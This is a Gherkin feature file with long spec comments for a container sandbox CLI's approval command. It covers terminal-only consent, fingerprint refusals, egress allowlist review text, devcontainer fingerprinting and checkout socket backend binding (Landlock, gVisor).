  # harness's own PATH (hiddenAlways hides them from callerPath): devcontainer, node and docker.
  # Each is exec.LookPath's answer passed through filepath.EvalSymlinks; when that lands on a mise
  # shim (the resolved file's base name is "mise"), the path `mise which <program>` prints, run
  # from the repository root where mise.toml pins the CLI, resolved the same way. A shim is never
  # linked or put on PATH: the product runs the CLI from "/" with a scratch HOME, where a shim
  # finds no mise.toml. w.devcontainerDir's "devcontainer" is a symbolic link to the resolved CLI,
  # and the product's PATH is w.devcontainerDir, the doctor fixture's host/bin, then the folders of
  # the resolved node and docker, each once. A program that cannot be resolved fails the Given as
  # a harness failure, never as the row's first Then. "its local
  # feature folder "<rel>" declares "privileged" as true" takes <rel> relative to the checkout
  # root, as "the checkout holds the local feature folder" does: ".devcontainer/itos-feature" is
  # <checkout>/.devcontainer/itos-feature, never <checkout>/.devcontainer/.devcontainer/itos-feature.
  # It writes there devcontainer-feature.json {"id":"itos-feature","version":"1.0.0","privileged":true}
  # and an executable install.sh, and adds to the manifest's features the folder's path relative
  # to the manifest's directory with a leading "./", here "./itos-feature" (filepath.Rel from the
  # manifest's directory, as devcontainerLocalFolder computes its id). The real CLI reports
  # userFeatureId exactly as the manifest wrote it, so a step that joins ".devcontainer" onto
  # <rel> again makes the CLI report "./.devcontainer/itos-feature" and fails the "first inspection
  # reports one file-path feature" Then even after a correct implementation. "the engine's
  # container list is unchanged" compares the daemon's containers before and after.
  # Step definitions for this row are the test turn's, not this spec's (the brief: the drafter
  # edits no Go file). Two definitions this branch carries from the earlier red commit 0ea4f62, in
  # features/devcontainer_steps_test.go, contradict the two Givens above, and the test turn
  # rewrites both to the text above in its test commit, before any feat commit:
  # - devcontainerEngineCheckout links exec.LookPath's answer without filepath.EvalSymlinks or
  #   `mise which`, and puts only node's folder on the product's PATH, not docker's. On
  #   ubuntu-latest (mise-action's shims, docker in /usr/bin, node in /usr/local/bin) a correct
  #   product would then report devcontainer.unavailable.
  # - devcontainerEngineFolder joins ".devcontainer" onto <rel> and writes the id "./"+<rel>, so
  #   for ".devcontainer/itos-feature" it makes .devcontainer/.devcontainer/itos-feature with the id
  #   "./.devcontainer/itos-feature". It must build the folder as root/<rel> and the id with
  #   filepath.Rel from the manifest's directory, as devcontainerLocalFolder does.
  # Neither rewrite changes what the red tree shows: the row fails at its first Then there,
  # which reads the product's fingerprint and no CLI output, so the red evidence the person
  # settled (the dispatch from a521ffd) stands, and a rewritten row passes on a correct build.
  # Engine shard: T-124 puts approval.feature in the "other" shard's features list in
  # .github/workflows/ci.yml, in shardOtherFiles (features/engine_shards_test.go) and in
  # pendingEngineFeatures on main first, because the red tree is the base plus test paths only and
  # a red_scenarios dispatch naming an @engine row in a file no shard names fails in every shard
  # (features/features_test.go's red shard check). This branch already carries the same ci.yml and
  # shardOtherFiles entry (67fd08e), so it merges main cleanly once T-124 lands. The red dispatch
  # for ID-APPROVAL-88 runs on a red commit built after T-124 is on main; it is this row's only
  # red evidence (STANDING.md:259). This is approval.feature's only @engine row; no other file
  # moves shards.
  @slice-97 @ID-APPROVAL-88 @engine @linux
  Scenario: The pinned devcontainer CLI's merged configuration and local feature folder reach the fingerprint
    Given an engine approval checkout on the native engine
    And its local feature folder ".devcontainer/itos-feature" declares "privileged" as true
    When doctor inspects before and after the devcontainer change "append one line to install.sh"
    Then the first inspection reports devcontainer member "/devcontainer/configuration/privileged" as true
    And the first inspection reports one file-path feature "./itos-feature" with the independently calculated folder digest
    And the second inspection's fingerprint differs from the first only at "/devcontainer/features"
    And the engine's container list is unchanged

  # Slice-102, the real CLI row (the person, 2026-12-08: a fake the real CLI would refuse passed
  # every scenario before). Real devcontainer CLI 0.86.0 and the host's Docker, CI's engine tier
  # only (approval.feature already sits in the "other" shard). The checkout is the engine
  # checkout of ID-APPROVAL-88, committed, then copied twice with git clone --no-local into other
  # scratch folders of different base names; the approval is the person's, at a terminal that
  # answers yes, in the main clone. The harmless command is one the fixture image holds.
  # Red first: today run knows no --project, so the first run ends with exit 2 at "each exits zero".
  @slice-102 @ID-APPROVAL-118 @engine @linux
  Scenario: Two git clones of one approved project start with its approval until a setting changes
    Given an engine approval checkout on the native engine
    And the checkout is committed and cloned twice with "git clone --no-local" into other folders
    And the main clone is approved at a terminal with "y"
    When the harmless command runs in each clone with "run --project {main} -- <command>"
    Then each run exits zero without a prompt
    When "runArgs" is changed in the second clone only
    And the harmless command runs in each clone with "run --project {main} -- <command>"
    Then the first clone's run exits zero without a prompt
    And the second clone's run exits with code 77 and says "run.approval-changed"
    When the harmless command runs in the first clone with "run -- <command>"
    Then it exits with code 77 and says "run.approval-missing"
    And the main clone's approval is unchanged and no container carries any run's label

  # Deliberate review and optional exact-fingerprint automation.
  # Smoke: terminal review and explicit consent publish the exact candidate in private temporary
  # host state without checkout execution or engine mutation
  @smoke
  @slice-4 @ID-APPROVAL-07 @local-engine-fixture
  Scenario: Review all effective settings before a terminal yes stores approval
    Given an approval checkout and isolated host state
    When bare approve runs at a terminal and receives "y" after the review
    Then the transcript shows all effective settings and offline restrictions before exactly one y/N prompt
    And it exits with code 0
    And the sole active approval is the exact candidate at generation "1" in protected host state
    And the checkout is unchanged and only approval state was written
    And no engine mutation or image acquisition was attempted

  @slice-4 @ID-APPROVAL-08 @local-engine-fixture
  Scenario Outline: Default refusal and declined review leave approval absent
    Given an approval checkout and isolated host state
    When bare approve runs at a terminal and receives "<answer>" after the review
    Then it reports terminal approval refusal "approve.declined" with exit 1 after showing the review
    And the approval checkout and host state are unchanged

    Examples:
      | answer |
      |        |
      | n      |
      | no     |
      | later  |
      | EOF    |

  @slice-4 @ID-APPROVAL-09 @local-engine-fixture
  Scenario: An unchanged approved checkout needs no second prompt
    Given an approval checkout and isolated host state
    And a seeded matching approval at generation "7"
    When bare approve runs at a terminal with no answer available
    Then it reports matching approval without prompting and exits with code 0
    And the active approval bytes and generation are unchanged

  # Slice-80 (rule in doctor.feature above ID-DOCTOR-35): a stored approval whose
  # engine and image are Linux arm64 is read back as valid. The NEW Given changes
  # only the selected local Engine API fixture: /version Arch arm64, /info
  # Architecture aarch64, the requested image's Architecture arm64 and, when the
  # fixture serves one, the pinned proxy image's Architecture arm64. It then
  # recomputes the independent approval oracle, which today writes amd64 for both,
  # from those fixture values, so a seed that follows it carries arm64. It calls
  # no product code and asserts nothing. Today this fails at the first Then:
  # approve reports doctor.engine.platform. With only the readiness half done it
  # still fails there, as the canonical decoder refuses an arm64 record.
  @slice-80 @ID-APPROVAL-71 @local-engine-fixture
  Scenario: A stored Linux arm64 approval reads back as matching without a prompt
    Given an approval checkout and isolated host state
    And the selected Engine API fixture reports Linux arm64 for the engine and every cached image
    And a seeded matching approval at generation "7"
    When bare approve runs at a terminal with no answer available
    Then it reports matching approval without prompting and exits with code 0
    And the active approval bytes and generation are unchanged

  @slice-4 @ID-APPROVAL-10 @local-engine-fixture
  Scenario: Re-approval reviews old and new values before replacing the active record
    Given an approval checkout and isolated host state
    And a seeded prior approval at generation "7" with a different application environment and workspace
    When bare approve runs at a terminal and receives " YES " after the review
    Then the transcript shows complete settings and sorted old-to-new differences before exactly one y/N prompt
    And the sole active approval is the exact candidate at generation "8" in protected host state
    And it exits with code 0

  @slice-4 @ID-APPROVAL-11 @local-engine-fixture
  Scenario Outline: Bare approve without a review terminal refuses and names the terminal
    Given an approval checkout and isolated host state
    And approval state is "<state>"
    When bare approve runs with "<streams>" and input "y"
    Then it reports approval problem "approve.confirmation-required" with exit 1
    And its guidance names "itos container approve" and "terminal"
    And it never prompts or records approval
    And the approval checkout and host state are unchanged

    Examples:
      | state    | streams                          |
      | missing  | redirected stdin and stdout      |
      | matching | redirected stdin and stdout      |
      | missing  | terminal stdin, redirected stdout|
      | missing  | redirected stdin, terminal stdout|

  # ID-APPROVAL-12 (the exact fingerprint approves the inspected candidate in plain and JSON
  # modes) is retired: every approval holds a devcontainer configuration, so no fingerprint approves
  # one without a terminal (the person, 2026-12-09). ID-APPROVAL-104 expects the same four modes to
  # refuse with approve.terminal-required, and ID-APPROVAL-07 covers a terminal yes storing exactly
  # the inspected candidate.

  # Slice-80: a terminal yes approves a Linux arm64 candidate, and the record stored is the oracle's
  # arm64 settings. The Given is ID-APPROVAL-71's. It was approved by the exact fingerprint until
  # 2026-12-09, when every approval began to need a terminal.
  # Today this fails at the first Then: approve reports doctor.engine.platform.
  @slice-80 @ID-APPROVAL-72 @local-engine-fixture
  Scenario: A terminal yes approves a Linux arm64 candidate
    Given an approval checkout and isolated host state
    And the selected Engine API fixture reports Linux arm64 for the engine and every cached image
    When bare approve runs at a terminal and receives "y" after the review
    Then it exits with code 0
    And the sole active approval is the exact candidate at generation "1" in protected host state
    And no engine mutation or image acquisition was attempted

  @slice-4 @ID-APPROVAL-13 @local-engine-fixture
  Scenario Outline: Malformed or stale fingerprints never grant consent
    Given an approval checkout and isolated host state
    When approve runs without a terminal with fingerprint "<value>" as JSON
    Then it reports approval problem "<rule>" with exit <exit>
    And no approval record or frozen input is produced

    Examples:
      | value                                      | rule                       | exit |
      | a valid SHA-256 fingerprint for old settings | approve.terminal-required | 1    |
      | a SHA-256 fingerprint for another checkout   | approve.terminal-required | 1    |
      | uppercase hexadecimal                       | approve.terminal-required | 1    |
      | a bare hexadecimal digest without sha256:   | approve.terminal-required | 1    |
      | an empty flag value                         | approve.terminal-required | 1    |
      | a short digest                              | approve.terminal-required | 1    |

  @slice-4 @ID-APPROVAL-14 @local-engine-fixture
  Scenario Outline: Consent cannot approve settings changed while the review was visible
    Given an approval checkout and isolated host state
    And a seeded prior approval at generation "2" with a different application environment and workspace
    When terminal approve shows its review, the fixture changes "<input>", and then answers yes
    Then it reports terminal approval refusal "approve.changed" with exit 1
    And the active approval bytes and generation are unchanged

    Examples:
      | input                        |
      | the policy manifest path     |
      | the manifest environment     |
      | the selected image config ID |

  # The record that the review compared against can stop being readable while the review is visible,
  # with the settings unchanged (a hostile workload can write protected state it can reach, or a disk
  # error can). The yes then reads it again: the existing state failure is reported as the approval
  # problem, the unreadable record is left as it is, and nothing is published or frozen.
  @slice-102 @ID-APPROVAL-121 @local-engine-fixture
  Scenario: Consent cannot replace a record that became unreadable while the review was visible
    Given an approval checkout and isolated host state
    And a seeded prior approval at generation "2" with a different application environment and workspace
    When terminal approve shows its review, the fixture changes "the active approval record", and then answers yes
    Then it reports terminal approval refusal "approval.state.invalid" with exit 1
    And the active approval bytes and generation are unchanged

  @slice-4 @ID-APPROVAL-15 @local-engine-fixture
  Scenario Outline: Consent cannot follow substituted checkout or engine identities
    Given an approval checkout and isolated host state
    When terminal approve shows its review, the fixture replaces "<identity>", and then answers yes
    Then it reports terminal approval refusal "approve.changed" with exit 1
    And no approval record or frozen input is produced
    And the replacement target is unchanged

    Examples:
      | identity             |
      | checkout root        |
      | embedded .git        |
      | daemon ID            |
      | socket device/inode  |

  # The egress allowlist under review. The rows of the first scenario are the words a person
  # consents to: every line of the block above ID-APPROVAL-36 but the settings themselves, whole
  # and in its order, because a fragment would also pass a line that says the opposite, such as
  # "SSH over 443 is allowed".
  @slice-26 @ID-APPROVAL-42 @local-engine-fixture
  Scenario: Review shows the exact host names and the profile that grants network before a yes stores approval
    Given an approval checkout and isolated host state
    And the checkout requests the allowlist "api.example.com registry.example.org"
    When bare approve runs at a terminal and receives "y" after the review
    Then the transcript shows all effective settings and the worker's restrictions before exactly one y/N prompt
    And the review before its prompt says, in this order:
      | text |
      | Effective settings: |
      | allowlist-v1: checkout mounted at /workspace; UID:GID override; no supplementary groups; read-only root; dropped capabilities; no-new-privileges; internal network with no route out; no credential grants; ephemeral tmpfs; pids limit 4096 |
      | This profile grants network. The worker can reach only these host names, through an owned proxy, by CONNECT on port 443: |
      | network.allow: api.example.com |
      | network.allow: registry.example.org |
      | No TLS interception: the proxy verifies the CONNECT name and the first ClientHello's SNI. |
      | It cannot see the HTTP Host inside TLS or anything after that hello, a second hello after a HelloRetryRequest included, so fronting remains a limit, as does a hello the upstream reads differently, and it cannot stop data sent to an allowed service. |
      | Clients that omit SNI or send ECH, and SSH over 443, are refused. |
      | The proxy logs each refusal, but a stored log is no proof that every refusal was kept: a log that ends early reads as a complete one. |
    And the review before its prompt lists exactly the requested host names
    And the review before its prompt does not say "network none"
    And the review before its prompt does not say "Effective offline settings"
    And it exits with code 0
    And the sole active approval is the exact candidate at generation "1" in protected host state
    And the checkout is unchanged and only approval state was written
    And no engine mutation or image acquisition was attempted

  # An open run grants a route out, so its review says so, whole line by whole line: a fragment
  # would also pass a review that still read "network none" under another title.
  @slice-106 @ID-APPROVAL-107 @local-engine-fixture
  Scenario: Review of an open run says it has a route out through the owned proxy
    Given an approval checkout and isolated host state
    And an egress-capable local Engine API fixture
    And the checkout requests open at policy version "3"
    When bare approve runs at a terminal and receives "y" after the review
    Then the transcript shows all effective settings and the worker's restrictions before exactly one y/N prompt
    And the review before its prompt says, in this order:
      | text |
      | Effective settings: |
      | open-v1: checkout mounted at /workspace; UID:GID override; no supplementary groups; read-only root; dropped capabilities; no-new-privileges; internal network whose only route out is an owned proxy to any host on port 443; no credential grants; ephemeral tmpfs; pids limit 4096 |
    And the review before its prompt does not say "network none"
    And the review before its prompt does not say "Effective offline settings"
    And it exits with code 0

  # The review reads the approved network mode, not one profile name: an open run that also keeps a
  # home is the profile open-home-v1, and its review still says the run has a route out.
  @slice-106 @ID-APPROVAL-108 @local-engine-fixture
  Scenario: Review of an open run with a home says it has a route out through the owned proxy
    Given an approval checkout and isolated host state
    And an egress-capable local Engine API fixture
    And the checkout requests open at policy version "3" with a volume home
    When bare approve runs at a terminal and receives "y" after the review
    Then the transcript shows all effective settings and the worker's restrictions before exactly one y/N prompt
    And the review before its prompt says, in this order:
      | text |
      | Effective settings: |
      | open-home-v1: checkout mounted at /workspace; UID:GID override; no supplementary groups; read-only root; dropped capabilities; no-new-privileges; internal network whose only route out is an owned proxy to any host on port 443; no credential grants; ephemeral tmpfs; pids limit 4096 |
    And the review before its prompt does not say "network none"
    And the review before its prompt does not say "Effective offline settings"
    And it exits with code 0

  # The profile words and the names come from the request, whatever the record says: the first two
  # rows change the list, where a build that read the record would name the old hosts under "only
  # these host names", and the last widens an offline approval, the one place such a build would
  # tell a person offline. The rows reach to the disclosure's last line, so a re-approval that cuts
  # it short fails.
  @slice-26 @ID-APPROVAL-43 @local-engine-fixture
  Scenario Outline: Re-approval reviews the old and new network before replacing the active record
    Given an approval checkout and isolated host state
    And the checkout requests <prior>
    And a seeded matching approval at generation "7"
    And the checkout then requests <current>
    When bare approve runs at a terminal and receives " YES " after the review
    Then the transcript shows differences "<pointers>" with old and new values before exactly one y/N prompt
    And the review before its prompt says, in this order:
      | text                              |
      | allowlist-v1:                     |
      | This profile grants network       |
      | No TLS interception               |
    And the review before its prompt lists exactly the requested host names
    And the review before its prompt does not say "network none"
    And the sole active approval is the exact candidate at generation "8" in protected host state
    And it exits with code 0

    Examples:
      | prior                                 | current                                         | pointers                                                                   |
      | the allowlist "a.example b.example"   | the allowlist "a.example b.example c.example"   | /policy/network/allow                                                      |
      | the allowlist "a.example b.example"   | the allowlist "a.example"                       | /policy/network/allow                                                      |
      | offline at policy version "1"         | the allowlist "a.example"                       | /policy/network/allow /policy/network/mode /policy/version /profile /proxy |

  @slice-26 @ID-APPROVAL-44 @local-engine-fixture
  Scenario: Narrowing an approved allowlist to offline reviews the offline profile
    Given an approval checkout and isolated host state
    And the checkout requests the allowlist "api.example.com"
    And a seeded matching approval at generation "3"
    And the checkout then requests offline at policy version "1"
    When bare approve runs at a terminal and receives "y" after the review
    Then the transcript shows all effective settings and the worker's restrictions before exactly one y/N prompt
    And the transcript shows differences "/policy/network/allow /policy/network/mode /policy/version /profile /proxy" with old and new values before exactly one y/N prompt
    And the review before its prompt says, in this order:
      | text                       |
      | Effective offline settings |
      | offline-v1:                |
      | network none               |
    And the review before its prompt does not say "This profile grants network"
    And its standard output does not say "This profile grants network"
    And its standard output does not say "network.allow:"
    And it exits with code 0
    And the sole active approval is the exact candidate at generation "4" in protected host state

  # The offline review and status at each version, against an approval of the other. The status
  # follows the review on the same terminal, so the standard output step reads both. A version 1
  # file with no record would pass today and could not fail before the work; here the first row
  # fails at the version 2 request and the second at the version 2 record today's check refuses.
  @slice-26 @ID-APPROVAL-57 @local-engine-fixture
  Scenario Outline: An offline request keeps the offline review and status at either policy version
    Given an approval checkout and isolated host state
    And the checkout requests offline at policy version "<approved>"
    And a seeded matching approval at generation "1"
    And the checkout then requests offline at policy version "<requested>"
    When bare approve runs at a terminal and receives "y" after the review
    Then the transcript shows all effective settings and the worker's restrictions before exactly one y/N prompt
    And the transcript shows differences "/policy/version" with old and new values before exactly one y/N prompt
    And the review before its prompt says, in this order:
      | text                                       |
      | Effective offline settings                 |
      | offline-v1:                                |
      | network none                               |
      | /policy/version: <approved> -> <requested> |
    And the review before its prompt does not say "This profile grants network"
    And its standard output does not say "This profile grants network"
    And it exits with code 0
    And the sole active approval is the exact candidate at generation "2" in protected host state

    Examples:
      | approved | requested |
      | 1        | 2         |
      | 2        | 1         |

  @slice-26 @ID-APPROVAL-45 @local-engine-fixture
  Scenario Outline: The optional exact fingerprint refuses an allowlist grant without a terminal
    Given an approval checkout and isolated host state
    And the checkout requests the allowlist "api.example.com registry.example.org"
    And approval state is "<state>"
    When approve runs without a terminal with the independently calculated exact fingerprint and "<mode>"
    Then it reports approval problem "approve.terminal-required" with exit 1
    And its guidance names "itos container approve" and "terminal"
    And it never prompts or records approval
    And the approval checkout and host state are unchanged
    And no engine mutation or image acquisition was attempted

    Examples:
      | state    | mode                      |
      | missing  | plain                     |
      | missing  | --json                    |
      | missing  | inherited ITOS_JSON=1     |
      | missing  | ITOS_JSON=1 with --no-json |
      | matching | --json                    |

  # Unchanged settings need no second consent. The terminal status still discloses
  # the full grant, and the remembered record is not rewritten.
  @slice-26 @ID-APPROVAL-46 @local-engine-fixture
  Scenario: Plain approval status says what the allowlist profile grants and cannot do
    Given an approval checkout and isolated host state
    And the checkout requests the allowlist "api.example.com registry.example.org"
    And a seeded matching approval at generation "1"
    When bare approve runs at a terminal with no answer available
    Then it reports matching approval without prompting and exits with code 0
    And the active approval bytes and generation are unchanged
    And its standard output says, in this order:
      | text |
      | "profile":"allowlist-v1" |
      | allowlist-v1: checkout mounted at /workspace; UID:GID override; no supplementary groups; read-only root; dropped capabilities; no-new-privileges; internal network with no route out; no credential grants; ephemeral tmpfs; pids limit 4096 |
      | This profile grants network. The worker can reach only these host names, through an owned proxy, by CONNECT on port 443: |
      | network.allow: api.example.com |
      | network.allow: registry.example.org |
      | No TLS interception: the proxy verifies the CONNECT name and the first ClientHello's SNI. |
      | It cannot see the HTTP Host inside TLS or anything after that hello, a second hello after a HelloRetryRequest included, so fronting remains a limit, as does a hello the upstream reads differently, and it cannot stop data sent to an allowed service. |
      | Clients that omit SNI or send ECH, and SSH over 443, are refused. |
      | The proxy logs each refusal, but a stored log is no proof that every refusal was kept: a log that ends early reads as a complete one. |
    And its standard output lists exactly the requested host names
    And its standard output does not say "network none"
    And its standard output does not say "Effective offline settings"

  # q-52 refuses every fingerprint for a network grant, regardless of its value.
  # The independent candidate oracle separately holds every bound setting.
  @slice-26 @ID-APPROVAL-47 @local-engine-fixture
  Scenario Outline: No fingerprint option can consent to an allowlist grant
    Given an approval checkout and isolated host state
    And the checkout requests the allowlist "api.example.com registry.example.org"
    When approve runs without a terminal with the independently calculated fingerprint of "<settings>" as JSON
    Then it reports approval problem "approve.terminal-required" with exit 1
    And its guidance names "itos container approve" and "terminal"
    And no approval record or frozen input is produced
    And the approval checkout and host state are unchanged

    Examples:
      | settings                                      |
      | the same checkout offline at policy version 1 |
      | the same checkout offline at policy version 2 |
      | the list without registry.example.org         |
      | the list with other.example added             |
      | the list with no proxy member                 |
      | the list bound to another proxy image digest  |
      | an empty flag value                           |
      | a malformed fingerprint                       |

  # A hostile workload can edit the file while the person reads the review.
  @slice-26 @ID-APPROVAL-48 @local-engine-fixture
  Scenario Outline: Consent cannot approve an allowlist changed while the review was visible
    Given an approval checkout and isolated host state
    And the checkout requests the allowlist "api.example.com registry.example.org"
    When terminal approve shows its review, the fixture changes "<edit>", and then answers yes
    Then it reports terminal approval refusal "approve.changed" with exit 1
    And no approval record or frozen input is produced
    And the host state is unchanged

    Examples:
      | edit                                      |
      | add the host name other.example           |
      | remove the host name registry.example.org |
      | request offline at policy version 1       |

  # 2037 is what ID-POLICY-58 lets a list hold, and 253 bytes with 63-byte labels is the longest
  # name slice-25 admits: approval adds no limit of its own. The doctor half reads the record back,
  # so a valid() narrower than the policy fails there, on an approval approve has just written.
  @slice-26 @ID-APPROVAL-49 @local-engine-fixture
  Scenario Outline: The longest list and the longest name the policy admits can be approved and still match
    Given an approval checkout and isolated host state
    And the checkout requests <request>
    When bare approve runs at a terminal and receives "y" after the review
    Then the transcript shows all effective settings and the worker's restrictions before exactly one y/N prompt
    And it exits with code 0
    And the sole active approval is the exact candidate at generation "1" in protected host state
    When itos-container runs with "doctor --json"
    Then doctor reports the independently calculated fingerprint and complete effective settings
    And its approval status is "matching"
    And it exits with code 0

    Examples:
      | request                                    |
      | an allowlist of 2037 generated host names  |
      | an allowlist of one host name of 253 bytes |

  # Slice-43: approval binds the checkout socket backend the host offers (charter, second
  # milestone, step 5: "Doctor names the backend a run will use, and the approval binds it";
  # with neither backend, run only on an approval that records "late host sockets reachable",
  # shown at approval). T-64 built the detector (internal/engine/checkoutsockets) and T-66 the
  # harness fixture that pins the kernel's Landlock answer and the fixture daemon's runtime
  # inventory. Slice-42 owns doctor's own report of the backend (its checkout_sockets member, its
  # plain backend line and the doctor.sockets.* rules with their exits); slice-44 owns run's
  # comparison and the session record; slice-45 status; slice-46 and slice-47 enforcement.
  # The implementer may commit freely in its own workspace; the host makes the landing commits.
  #
  # Settled by the person in q-89 (2026-11-22), not to be re-decided: when the host offers no
  # checkout socket backend, only the person at a real terminal may consent to "late host sockets
  # reachable". Every --fingerprint approval of such a candidate is refused with
  # approve.terminal-required, exactly as for network and credential grants, and that refusal
  # precedes the fingerprint format and mismatch checks. Bare non-terminal or JSON approval of
  # such a candidate keeps approve.confirmation-required, whose fix names only the terminal form.
  # The same answer assigned the ten IDs ID-APPROVAL-61 to 70 to this block, in file order.
  #
  # Ordering: this slice reuses slice-42's shared detection and its doctor.sockets.* rules, so
  # slice-42 is a prerequisite: slice-43 is taken only after slice-42 lands, and its depends_on
  # must name slice-42 beside T-64 (the coordinator records that through itos). When slice-42's
  # spec lands, the "doctor.sockets." prefix and the readiness placement below are checked against
  # it; this slice adopts slice-42's rules as written there. Approval reads the selection from
  # the same readiness inspection doctor reports, one detection per inspection: T-64's Detector,
  # assembled in cmd for doctor and approve, never a second detector. Approve's re-inspection
  # after consent detects again. File-only modes (doctor --policy-only and the like) never
  # detect. A detection that does not confirm a selection is slice-42's readiness problem, which
  # approve reports before any review or prompt, as it reports doctor.image.missing; approval
  # adds no rule of its own and never treats a failure as "neither".
  #
  # Canonical settings v1 gain one member under every profile, offline-v1, allowlist-v1 and their
  # credential and home forms alike; no profile is renamed and schema stays 1:
  #   checkout_sockets:{backend:"landlock"}
  #   checkout_sockets:{backend:"gvisor"}
  #   checkout_sockets:{backend:"neither",late_host_sockets:"reachable"}
  # one per confirmed Selection (port.Landlock, port.GVisor, port.Neither). The neither form
  # records the charter's words literally, so slice-44 and slice-45 read them from the record.
  # Every candidate this binary forms carries the member. A stored record is valid with one of
  # those three values or with no member at all, the last being an approval recorded before this
  # slice; anything else, including an empty object, another backend, any other spelling, a
  # late_host_sockets member beside landlock or gvisor, neither without it, or another member,
  # is approval.state.invalid (valid() in internal/engine/approval/canonical/json.go). A record
  # without the member never matches a candidate: it reads as changed, never as invalid, so the
  # person reviews the binding once. An older binary refuses a record with the member as
  # approval.state.invalid, which fails closed; downgrade stays with
  # p2-control-state-upgrade-contract. The differences walk compares /checkout_sockets as one
  # value, as it does containerEnv: any change is one difference at /checkout_sockets holding the
  # whole old and new objects, null where a side has none.
  #
  # Run in this slice does not observe the selection: its local and post-inspection candidates take
  # /checkout_sockets from the active record as it stands, absence included, before the exact
  # comparisons. So the member neither admits nor refuses a run, run's diagnostics never name it,
  # and the session snapshot freezes the approved value. Slice-44 replaces this with the host's
  # current selection and its own refusal. Nothing here mounts an init or selects runsc.
  #
  # RequiresTerminal also holds for a candidate whose selection is Neither. approve.terminal-required
  # then says "Network or credential grants, and late host sockets reachable, require the person at
  # a terminal", with today's fix. Matching terminal approval still neither prompts nor rewrites.
  #
  # Bare approve's review prints these lines after the profile, network, credential and home
  # disclosures and before the unused fields, the differences and the y/N prompt. Plain approve
  # status prints the same lines after its grant lines and before "Review with itos container
  # approve", so an unchanged approval says them too. JSON gains nothing: effective already
  # carries the member. Only the candidate's value is read, never the record's.
  #   landlock:
  #     Checkout socket backend: landlock
  #     This approval binds Landlock ABI 9 or later as the mechanism that is to keep host Unix sockets created in the checkout after startup away from the worker.
  #     Run does not enforce it yet: until it does, the startup scan is the only protection, and a host Unix socket created or swapped into the checkout after startup stays reachable.
  #   gvisor: the same three lines, with "gvisor" and "gVisor, the daemon's runsc runtime with
  #     host-uds none," in place of "landlock" and "Landlock ABI 9 or later".
  #   neither:
  #     Checkout socket backend: neither
  #     late host sockets reachable: this host offers neither Landlock ABI 9 or later nor gVisor.
  #     The startup scan refuses host Unix sockets already in the checkout, but a host Unix socket created or swapped into the checkout after startup stays reachable from the worker.
  #     Approving records late host sockets reachable, and only the person at a terminal can give that consent.
  # The third landlock and gvisor line is an honest interim: slice-46 and slice-47 each remove it
  # for their backend once run enforces it with runtime evidence. The words are ASCII and the
  # value is a validated constant, so they need no escaping.
  #
  # docs/CLI.md (approve), docs/CONFIG.md (the record's member and its validity), docs/security.md
  # (what approval binds, terminal-only consent to the weaker mode, no enforcement yet) and arc42's
  # checkoutsockets row ("bound to doctor by slice-42 and to approval by slice-43") say the same.
  # The implementing commit also adds unit tests for what no scenario here sees: canonical's
  # valid() and candidate rows for each selection, the one-value difference, run's adoption of the
  # record's member, presentation_test.go's lines for each backend, and the approve domain's
  # terminal-required before format and mismatch for a Neither candidate.
  #
  # Harness. The oracle (approvalOracle) adds checkout_sockets from the selection the world's host
  # offers, computed by T-64's rules from fixture inputs alone, never from product output: the
  # kernel answer the world pins, else the harness's own version query; then, below ABI 9 or on
  # ENOSYS or EOPNOTSUPP, the world's runtime inventory (the fixture daemon's chosen one, or on the
  # real engine what the harness's own GET /info reports). Any other answer is a fixture error
  # naming the host. "an approval checkout and isolated host state" pins nothing and chooses
  # "runc and runsc" on every fixture daemon its world starts, replacement daemons included, so
  # existing approval scenarios see Landlock on an ABI 9 host and gVisor below it, and their
  # fingerprint approvals keep working. Approve's terminal routes and the streams route adopt
  # T-66's wrapper here; runEnv already has it. New steps, each only fixture setup or a reading
  # of actual output or records:
  # - "the approval host (then )offers checkout sockets through kernel answer "<answer>" and
  #   runtime inventory "<inventory>"" pins the answer and chooses the inventory with T-66's
  #   helpers, recomputes the oracle and recaptures the tree.
  # - "a seeded matching approval at generation "<g>" that bound checkout sockets "<binding>""
  #   seeds the oracle's settings with that binding: landlock, gvisor, neither (with
  #   late_host_sockets reachable) or nothing (no member), its fingerprint recomputed.
  # - "its approval effective settings bind checkout sockets "<binding>"" reads the last JSON's
  #   approval.effective.checkout_sockets against that same mapping.
  # - "it reports a checkout socket prerequisite problem without showing a review or prompting"
  #   reads the terminal transcript and error output: no y/N prompt, no "Effective" or "Checkout
  #   socket backend:" line, no "late host sockets reachable", exactly one problem whose rule
  #   begins "doctor.sockets.", and a nonzero exit.
  # - "the fixture gives the active approval the checkout socket member <member> and doctor runs as
  #   JSON" reads the text between "member " and " and doctor" as literal JSON, unquoted since the
  #   rows hold quotes, sets it as the record's checkout_sockets, recomputes the fingerprint,
  #   recaptures the tree and runs doctor --json.
  # - "its guidance does not name "<text>"" fails when stdout or stderr contains the text, the
  #   same streams "its guidance names" reads; in JSON mode those hold the problem and its fix.
  # approvalEdit gains "the kernel's Landlock answer to <answer>" (re-pins, as T-66 allows while
  # an invocation runs) and "the runtime inventory to <inventory>"; each acts while the review is
  # shown, and the oracle keeps the reviewed candidate.
  # Red first: today no command detects, so every candidate lacks the member the oracle carries,
  # and every record holding it is refused as an unknown member, approval.state.invalid.

  @wip @slice-43 @ID-APPROVAL-61 @local-engine-fixture
  Scenario Outline: Doctor's approval candidate binds the checkout socket backend the host offers
    Given an approval checkout and isolated host state
    And the approval host offers checkout sockets through kernel answer "<answer>" and runtime inventory "<inventory>"
    When itos-container runs with "doctor --json"
    Then doctor reports the independently calculated fingerprint and complete effective settings
    And its approval effective settings bind checkout sockets "<binding>"
    And doctor reports approval "missing" and names "itos container approve"
    And it exits with code 0
    And the approval checkout and host state are unchanged

    # Landlock settles detection even where runsc is registered; the last rows confirm absence.
    Examples:
      | answer     | inventory      | binding  |
      | ABI 9      | runc only      | landlock |
      | ABI 12     | runc and runsc | landlock |
      | ABI 8      | runc and runsc | gvisor   |
      | ENOSYS     | runc and runsc | gvisor   |
      | ABI 8      | runc only      | neither  |
      | EOPNOTSUPP | runc only      | neither  |

  @wip @slice-43 @ID-APPROVAL-62 @local-engine-fixture
  Scenario Outline: Review names the bound checkout socket backend before a yes records it
    Given an approval checkout and isolated host state
    And the approval host offers checkout sockets through kernel answer "<answer>" and runtime inventory "<inventory>"
    When bare approve runs at a terminal and receives "y" after the review
    Then the transcript shows all effective settings and offline restrictions before exactly one y/N prompt
    And the review before its prompt says, in this order:
      | text |
      | Checkout socket backend: <backend> |
      | This approval binds <mechanism> as the mechanism that is to keep host Unix sockets created in the checkout after startup away from the worker. |
